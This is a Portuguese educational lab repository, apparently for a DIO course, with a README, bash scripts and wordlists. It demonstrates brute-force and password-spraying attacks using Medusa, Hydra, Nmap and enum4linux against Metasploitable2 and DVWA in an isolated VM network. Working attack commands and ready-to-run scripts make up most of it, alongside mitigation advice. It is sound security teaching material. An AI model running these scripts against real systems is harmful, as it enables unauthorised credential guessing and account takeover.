# Arquivos gerados para o repositório `bruteforce-medusa-dio`

Este documento contém o conteúdo pronto para colar nos arquivos do repositório: `README.md`, scripts em `/scripts` e wordlists em `/wordlists`.

---

## README.md

````markdown
# Projeto DIO — Ataques de Força Bruta com Kali Linux e Medusa

## Objetivo
Implementar e documentar ataques de força bruta controlados usando Kali Linux (VM), Metasploitable2/DVWA (VM vulnerável) e a ferramenta Medusa (com apoio de outras ferramentas quando aplicável). Demonstrar execução, validação e mitigação.

## Ambiente
- VirtualBox
  - VM1: Kali Linux (atualizada)
  - VM2: Metasploitable2 (ou DVWA em LAMP)
- Rede: Host-Only / Internal Network (isolada do host público)

### Configuração rápida de rede no VirtualBox
1. Criar Host-only adapter.
2. Configurar ambas VMs para usar o adaptador Host-only.
3. Verificar conectividade: `ping <IP_alvo>`.

## Ferramentas usadas
- Kali Linux (terminal)
- Medusa
- Nmap (recon)
- enum4linux / smbclient (enumeração SMB)
- Hydra (opcional: formulários web)
- DVWA (aplicação vulnerável para testes web)
- Metasploitable2 (máquinas vulneráveis para FTP/SMB)

## Planejamento dos testes
1. Reconhecimento (Nmap) — identificar serviços (FTP, SMB, HTTP).
2. Ataque de força bruta em FTP com Medusa.
3. Brute force em formulário web (DVWA) — Hydra / script automatizado.
4. Password spraying em SMB com enumeração de usuários (enum4linux -> wordlist -> Medusa/Hydra).
5. Documentar: comandos, wordlists, evidências (prints), recomendações.

## Comandos e exemplos (executar no Kali)

### 1) Reconhecimento com Nmap
```bash
# Scan rápido de portas e serviços
nmap -sS -sV -p- -T4 <IP_ALVO>

# Scan mais focado
nmap -sV -p 21,22,80,139,445 --script vuln <IP_ALVO>
````

### 2) Força bruta FTP com Medusa

Exemplo com wordlists pequenas:

```bash
# listar módulos disponíveis do medusa (confirme módulos)
medusa -h

# comando de exemplo — tentativa de senha única por usuário (FTP)
medusa -h <IP_ALVO> -u ftpuser -P wordlists/small-passlist.txt -M ftp -f

# atacar múltiplos usuários e senhas
medusa -h <IP_ALVO> -U wordlists/small-userlist.txt -P wordlists/small-passlist.txt -M ftp
```

Observações:

* `-M ftp` indica módulo FTP.
* `-U` arquivo com usuários; `-P` arquivo com senhas.
* `-f` parar após encontrar credencial válida (quando aplicável).

### 3) Ataque em formulário web (DVWA)

Medusa tem módulos HTTP, mas se o `http_form` não estiver disponível ou se preferir, use Hydra:

Exemplo com Hydra:

```bash
# identificar o formulário (use Burp/DevTools para obter parâmetros: login=, password=, caminho /dvwa/vulnerabilities/brute/)
hydra -l admin -P wordlists/small-passlist.txt <IP_ALVO> http-post-form "/dvwa/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:F=incorrect"
```

Explicação:

* Substitua o caminho e os parâmetros conforme o formulário real.
* `F=incorrect` indica parte da resposta que mostra falha de login (ajuste conforme DVWA).

Script de exemplo (scripts/dvwa_bruteforce_hydra.sh):

```bash
#!/bin/bash
ALVO="$1"
USUARIO="$2"
WORDLIST="$3"
# Exemplo:
# ./dvwa_bruteforce_hydra.sh 192.168.56.101 admin wordlists/small-passlist.txt
hydra -l "$USUARIO" -P "$WORDLIST" "$ALVO" http-post-form "/dvwa/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:F=incorrect"
```

### 4) Enumeração SMB e password spraying

1. Enumerar usuários e shares:

```bash
# enum4linux para recolher usuários e info SMB
enum4linux -a <IP_ALVO>

# listar shares
smbclient -L //<IP_ALVO> -N
```

2. Password spraying (tentar poucas senhas contra muitos usuários):

```bash
# exemplo medusa para SMB (módulo smbnt / smb)
medusa -h <IP_ALVO> -U wordlists/small-userlist.txt -P wordlists/small-passlist.txt -M smbnt
```

Se o seu Medusa não tiver `smbnt`, use Hydra:

```bash
hydra -L wordlists/small-userlist.txt -P wordlists/small-passlist.txt smb://<IP_ALVO>
```

### 5) Validação de acessos (após sucesso)

* FTP: conectar com `ftp <IP_ALVO>`, inserir credenciais encontradas.
* SSH: `ssh user@<IP_ALVO>` (se aplicável).
* SMB: `smbclient //IP/share -U usuario%senha`.

## Wordlists de exemplo (wordlists/small-passlist.txt)

```
123456
password
admin
12345
qwerty
welcome
```

(wordlists/small-userlist.txt)

```
root
admin
user
ftp
test
```

> Recomenda-se usar wordlists maiores (SecLists) em cenários de auditoria autorizada; aqui entregue listas curtas para demonstração.

## Evidências sugeridas

* Prints do Nmap mostrando serviços.
* Terminal com saída do Medusa/Hydra indicando credenciais encontradas.
* Conexão validando acesso (ftp, smbclient).
* Arquivo `reports/evidencias.md` com passo a passo e timestamp.

## Recomendações de mitigação (práticas)

1. Políticas de senha fortes: comprimento mínimo, complexidade e bloqueio progressivo.
2. Rate limiting e bloqueio de IP após tentativas falhas repetidas.
3. Uso de autenticação multifator (MFA).
4. Desabilitar serviços desnecessários; remover contas padrão.
5. Monitoramento de logs e alertas (SIEM).
6. Segmentar rede e aplicar firewalls para restringir acesso a serviços sensíveis.

## Observações legais e éticas

* Executar esses testes apenas em ambientes controlados e com autorização explícita.
* Documentar consentimentos e escopo antes de qualquer teste.

## Referências e leituras (recomendações)

* Documentação oficial do Medusa, Nmap, DVWA, Kali Linux.
* Repositórios e wordlists como SecLists (usar com responsabilidade).

```
```

---

## scripts/dvwa_bruteforce_hydra.sh

```bash
#!/bin/bash
# Uso: ./dvwa_bruteforce_hydra.sh <ALVO> <USUARIO> <WORDLIST>
# Exemplo: ./dvwa_bruteforce_hydra.sh 192.168.56.101 admin wordlists/small-passlist.txt

ALVO="$1"
USUARIO="$2"
WORDLIST="$3"

if [ -z "$ALVO" ] || [ -z "$USUARIO" ] || [ -z "$WORDLIST" ]; then
  echo "Uso: $0 <ALVO> <USUARIO> <WORDLIST>"
  exit 1
fi

# Ajuste o caminho e o parâmetro F= conforme a resposta de falha do formulário DVWA
hydra -l "$USUARIO" -P "$WORDLIST" "$ALVO" http-post-form "/dvwa/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:F=incorrect"
```

---

## scripts/smb_enum_and_spray.sh

```bash
#!/bin/bash
# Uso: ./smb_enum_and_spray.sh <IP_ALVO>
# Exemplo: ./smb_enum_and_spray.sh 192.168.56.102

IP="$1"
USERLIST="wordlists/small-userlist.txt"
PASSLIST="wordlists/small-passlist.txt"

if [ -z "$IP" ]; then
  echo "Uso: $0 <IP_ALVO>"
  exit 1
fi

OUTDIR="reports"
mkdir -p "$OUTDIR"

echo "[*] Iniciando enumeração SMB com enum4linux"
enum4linux -a "$IP" | tee "$OUTDIR/enum4linux_$(date +%F_%T).txt"

echo "[*] Listando shares (smbclient)"
smbclient -L "//$IP" -N | tee "$OUTDIR/smb_shares_$(date +%F_%T).txt"

echo "[*] Tentativa de password spraying com medusa (smbnt)"
# Se o medusa não suportar smbnt, use a linha comentada com hydra
medusa -h "$IP" -U "$USERLIST" -P "$PASSLIST" -M smbnt || \
  echo "Medusa smbnt falhou; tente usar hydra: hydra -L $USERLIST -P $PASSLIST smb://$IP"

# Exemplo alternativo com hydra (descomente se desejar)
# hydra -L "$USERLIST" -P "$PASSLIST" smb://"$IP"
```

---

## wordlists/small-passlist.txt

```text
123456
password
admin
12345
qwerty
welcome
```

## wordlists/small-userlist.txt

```text
root
admin
user
ftp
test
```

---

## Observação final

Permissões: após colar os scripts no repositório, execute `chmod +x scripts/*.sh` na VM Kali antes de usar.

Boa prática: mantenha o lab isolado (Host-only) e documente autorização antes de executar quaisquer testes.
